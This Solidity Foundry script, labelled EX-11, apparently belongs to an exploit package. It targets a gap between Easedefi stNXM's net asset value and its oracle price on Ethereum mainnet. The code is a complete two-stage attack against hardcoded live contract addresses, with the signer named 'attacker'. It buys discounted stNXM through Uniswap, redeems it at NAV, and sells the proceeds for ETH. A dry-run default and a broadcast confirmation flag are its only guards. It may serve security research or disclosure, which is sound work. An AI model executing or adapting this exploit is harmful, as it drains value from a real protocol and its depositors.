// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETHS is IERC20S {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IStNXMS is IERC20S {
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function withdrawFinalize(address user) external;
    function withdrawals(address) external view returns (uint48 requestTime, uint104 shares);
    function withdrawDelay() external view returns (uint256);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function paused() external view returns (bool);
}
interface IStNxmOracleS { function price() external view returns (uint256); }
interface ISwapRouterS {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @notice Guarded reference execution package for EX-11 (Easedefi stNXM virtual-LP NAV gap).
/// Default behavior is DRY-RUN: forge script is run without --broadcast; run.sh requires
/// CONFIRM_BROADCAST=YES_BROADCAST_EX11 for an actual broadcast.
/// Stages (EX11_STAGE): "request" (T0 buy wNXM -> buy stNXM -> redeem request) and
/// "finalize" (T0+withdrawDelay: withdrawFinalize -> sell wNXM -> unwrap WETH).
contract Ex11Ease is Script {
    address constant STNXM  = 0x5B423e07dFBA087D72840851F63A51CBe1967CdA;
    address constant WNXM   = 0x0d438F3b5175Bebc262bF23753C1E53d03432bDE;
    address constant WETH   = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant STPOOL = 0xfD5bAEBc1b49b870BA8BCFC11c1F4e085C4B2Fbc;
    address constant ORACLE = 0x3ce04FFcFa90653e932578345e70905D4768112C;
    address constant ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;

    IStNXMS constant st = IStNXMS(STNXM);
    IERC20S constant wn = IERC20S(WNXM);
    IWETHS constant weth = IWETHS(WETH);

    function run() external {
        _preflight();
        bool preflightOnly = vm.envOr("EX11_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("EX11 preflight-only OK (no transaction signed or sent)");
            _logEconomics();
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory stage = vm.envOr("EX11_STAGE", string("request"));
        vm.startBroadcast(pk);
        if (keccak256(bytes(stage)) == keccak256(bytes("request"))) {
            _request(attacker);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("finalize"))) {
            _finalize(attacker);
        } else {
            revert("EX11_STAGE must be request or finalize");
        }
        vm.stopBroadcast();
    }

    function _preflight() internal view {
        require(block.chainid == 1, "EX11: chain-id must be 1");
        require(!st.paused(), "EX11: stNXM paused");
        require(st.withdrawDelay() == 172800, "EX11: withdrawDelay changed");
        uint256 nav = st.convertToAssets(1e18);
        uint256 twap = IStNxmOracleS(ORACLE).price() / 1e18; // oracle returns 1e36-scaled wNXM/stNXM
        require(nav > 0 && twap > 0, "EX11: zero NAV/TWAP");
        require(twap < nav, "EX11: no NAV discount - abort");
        // abort if discount is effectively gone (require at least 0.01 wNXM/stNXM = ~1% gap)
        require(nav - twap >= 0.01e18, "EX11: NAV discount too small - abort");
    }

    function _logEconomics() internal view {
        uint256 nav = st.convertToAssets(1e18);
        uint256 twap = IStNxmOracleS(ORACLE).price() / 1e18;
        console2.log("block.chainid", block.chainid);
        console2.log("block.number", block.number);
        console2.log("nav wNXM/stNXM 1e18", nav);
        console2.log("twap wNXM/stNXM 1e18", twap);
        console2.log("discount wNXM/stNXM 1e18", nav - twap);
        console2.log("paused", st.paused());
        console2.log("withdrawDelay", st.withdrawDelay());
        (uint48 rt, uint104 shares) = st.withdrawals(msg.sender);
        console2.log("pending request time", uint256(rt));
        console2.log("pending request shares", uint256(shares));
    }

    function _request(address attacker) internal {
        uint256 wethIn = vm.envOr("EX11_WETH_IN", uint256(0.8 ether));
        require(wethIn > 0 && wethIn <= 2 ether, "EX11: WETH_IN out of guard range");
        uint256 minWnxmOut = vm.envOr("EX11_MIN_WNXM_OUT", uint256(1));
        weth.deposit{value: wethIn}();
        weth.approve(ROUTER, wethIn);
        uint256 wnxmOut = ISwapRouterS(ROUTER).exactInputSingle(
            ISwapRouterS.ExactInputSingleParams({
                tokenIn: WETH, tokenOut: WNXM, fee: 3000, recipient: attacker,
                deadline: block.timestamp, amountIn: wethIn,
                amountOutMinimum: minWnxmOut, sqrtPriceLimitX96: 0
            })
        );
        require(wnxmOut > 0, "EX11: zero wNXM out");
        wn.approve(ROUTER, wnxmOut);
        ISwapRouterS(ROUTER).exactInputSingle(
            ISwapRouterS.ExactInputSingleParams({
                tokenIn: WNXM, tokenOut: STNXM, fee: 500, recipient: attacker,
                deadline: block.timestamp, amountIn: wnxmOut,
                amountOutMinimum: 1, sqrtPriceLimitX96: 0
            })
        );
        uint256 shares = st.balanceOf(attacker);
        require(shares > 0, "EX11: zero stNXM");
        st.redeem(shares, attacker, attacker);
        (uint48 rt, uint104 pendingShares) = st.withdrawals(attacker);
        require(pendingShares == shares && rt > 0, "EX11: redeem request not recorded");
        console2.log("EX11 request recorded: wNXM in", wnxmOut);
        console2.log("EX11 stNXM shares requested", shares);
        console2.log("EX11 requestTime", uint256(rt));
        console2.log("EX11 readyTime", uint256(rt) + st.withdrawDelay());
        console2.log("EX11 finalize expiry (returns shares)", uint256(rt) + st.withdrawDelay() + 1 days);
    }

    function _finalize(address attacker) internal {
        (uint48 rt, uint104 shares) = st.withdrawals(attacker);
        require(shares > 0 && rt > 0, "EX11: no pending withdrawal request");
        require(block.timestamp >= uint256(rt) + st.withdrawDelay(), "EX11: withdrawDelay not reached");
        require(block.timestamp <= uint256(rt) + st.withdrawDelay() + 1 days, "EX11: finalize window expired (shares would be returned)");
        st.withdrawFinalize(attacker);
        uint256 wnxmBal = wn.balanceOf(attacker);
        require(wnxmBal > 0, "EX11: no wNXM received after finalize");
        uint256 minWethOut = vm.envOr("EX11_MIN_WETH_OUT", uint256(1));
        wn.approve(ROUTER, wnxmBal);
        uint256 wethOut = ISwapRouterS(ROUTER).exactInputSingle(
            ISwapRouterS.ExactInputSingleParams({
                tokenIn: WNXM, tokenOut: WETH, fee: 3000, recipient: attacker,
                deadline: block.timestamp, amountIn: wnxmBal,
                amountOutMinimum: minWethOut, sqrtPriceLimitX96: 0
            })
        );
        uint256 wethBal = weth.balanceOf(attacker);
        if (wethBal > 0) weth.withdraw(wethBal);
        console2.log("EX11 finalized wNXM", wnxmBal);
        console2.log("EX11 sold wNXM -> WETH", wethOut);
        console2.log("EX11 unwrapped WETH to ETH", wethBal);
    }
}
